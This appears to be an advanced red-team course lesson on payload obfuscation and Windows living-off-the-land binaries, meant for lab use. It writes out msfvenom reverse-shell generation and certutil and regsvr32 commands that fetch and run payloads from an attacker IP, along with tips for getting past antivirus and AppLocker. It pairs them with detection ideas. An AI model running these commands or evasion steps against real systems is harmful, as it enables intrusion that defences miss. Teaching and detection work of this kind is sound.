---
title: Obfuscation and Living-off-the-Land (LOLBins)
status: draft
level: advanced
time: 75 min
created: 2026-12-20
prerequisites: [09-evasion/01-av-edr-concepts]
tools: [msfvenom, powershell, lolbas]
lab-safe: yes
---

# Lesson 09.02 — Obfuscation and Living-off-the-Land (LOLBins)

> After this lesson you can apply basic payload obfuscation (encoding, recompiling, template injection) and use trusted built-in binaries (LOLBins/LOLBAS) to run and transfer code with a lower footprint — in your lab.

## 1. Concept

Two complementary low-footprint techniques:

- **Obfuscation:** change a payload's bytes/structure so static signatures miss it — re-encode strings, rename symbols, recompile from source, or inject shellcode into a benign template. Defeats *static* detection, not behavioural.
- **Living off the land (LOLBins / LOLBAS):** use binaries already trusted and present on the system (`certutil`, `rundll32`, `regsvr32`, `mshta`, `wmic`, `bitsadmin`) to download/execute/proxy. "Unknown binary" heuristics don't fire because the binary is Microsoft-signed.

Analogy: obfuscation is a disguise; living off the land is wearing the building's own uniform instead of bringing your own.

New terms (→ `GLOSSARY.md`): **obfuscation**, **encoder**, **template/shellcode injection**, **LOLBin/LOLBAS**, **signed binary proxy execution**.

## 2. Why it matters

- **Defender's view:** LOLBins are a top ATT&CK theme — you detect them by *behaviour* (certutil downloading, regsvr32 fetching a remote scriptlet), not by blocking the binary. This drives real detection rules.
- **Attacker's view:** often enough to beat basic Defender on OSCP boxes without a full custom loader; LOLBins also solve transfer/execution when your tools are blocked.

## 3. Essential techniques / commands

| Technique | What it does |
|---------|--------------|
| `msfvenom ... -e x86/shikata_ga_nai -i 10` | Encode a payload (weak vs modern AV, but illustrative) |
| `msfvenom ... -x calc.exe -k` | Inject into a legit template binary |
| Recompile from C/C#/Nim source | New bytes, no known signature |
| `certutil -urlcache -f http://LHOST/f.exe f.exe` | LOLBin download |
| `regsvr32 /s /n /u /i:http://LHOST/f.sct scrobj.dll` | LOLBin remote exec |
| `rundll32 / mshta / bitsadmin` | Other signed-binary exec/transfer |
| PowerShell: Base64 `-enc`, string concat/`-join` | Script obfuscation (AMSI still scans runtime) |

See the **LOLBAS** project (lolbas-project.github.io) for the full catalogue of what each binary can be abused to do.

## 4. Demonstration

**Obfuscate by recompiling** beats on-disk signatures where an encoder won't:

```bash
# instead of a stock meterpreter exe, generate raw shellcode and compile your own loader (lab):
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.56.1 LPORT=443 -f c
# paste into a minimal C loader, compile with mingw -> novel bytes
```

Encoding alone (legacy, for understanding only):

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.56.1 LPORT=443 \
  -e x86/shikata_ga_nai -i 10 -f exe -o enc.exe   # modern AV still catches this
```

**LOLBin transfer + execute** (when your usual tooling is blocked):

```powershell
certutil -urlcache -f http://192.168.56.1/rev.exe %TEMP%\rev.exe
%TEMP%\rev.exe
```

**LOLBin proxy execution:**

```powershell
regsvr32 /s /n /u /i:http://192.168.56.1/evil.sct scrobj.dll
```

What to notice: encoders barely dent modern AV — *recompiling from source* or template injection changes far more. LOLBins don't hide behaviour: `certutil` reaching out to an IP is itself a detection. So obfuscation defeats static checks; behaviour still shows. Pair this directly with the blue-team detection lesson — build the Sysmon rule for `certutil` downloads after you run it.

## 5. Hands-on practice

Target: *your own Windows lab VM (Defender on).*

1. Confirm a stock msfvenom exe is caught on disk.
2. Generate raw shellcode and compile a minimal loader; re-test the on-disk verdict.
3. Transfer a file with `certutil` and execute it; note it runs where your other method was blocked.
4. Observe the Sysmon/Defender events each technique generates.
5. Write the detection you'd build for the LOLBin you used.

## 6. Verification

- [ ] I changed a payload's static verdict by recompiling/templating.
- [ ] I used at least one LOLBin to transfer and run code.
- [ ] I captured the telemetry each left behind.
- [ ] I wrote a matching detection idea.

## 7. Check yourself

1. Why does recompiling from source beat an msfvenom encoder?
2. Why do LOLBins evade "unknown binary" heuristics?
3. What does obfuscation *not* defeat?
4. Give one detection for `certutil` abuse.

(Answers at the bottom.)

## 8. Ethics and safety note

These are dual-use and squarely in ATT&CK. Lab/authorized only; only toggle AV on machines you own. Do not distribute obfuscated malware. The strongest reason to learn this is to detect it. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save each technique, its AV verdict, the telemetry, and your detection ideas to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add evasion 09.02 (obfuscation and lolbins)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| Loader still caught | Known shellcode pattern | Encrypt shellcode, decrypt in memory; change loader |
| certutil blocked | ASR/AppLocker rule | Try another LOLBin (bitsadmin, PowerShell IWR) |
| regsvr32 .sct fails | Blocked scriptlet | Use a different LOLBAS entry; check the catalogue |
| PowerShell blocked | AMSI/CLM | Needs AMSI handling (09.01) or a non-PS path |

## Further reading

- LOLBAS project; MITRE ATT&CK T1218 (signed binary proxy), T1027 (obfuscation); `07-blue-team/`.

## Answers

1. Encoders leave a decoder stub and known payload that AV signatures recognize; recompiling produces genuinely new, unsignatured bytes.
2. The binaries are legitimate, Microsoft-signed, and expected on the system, so "untrusted executable" logic doesn't apply.
3. Behavioural/EDR detection — the actions the payload takes are unchanged by rearranging its bytes.
4. Alert when `certutil.exe` is launched with a URL/`-urlcache -f` argument (Sysmon Event ID 1 command line).
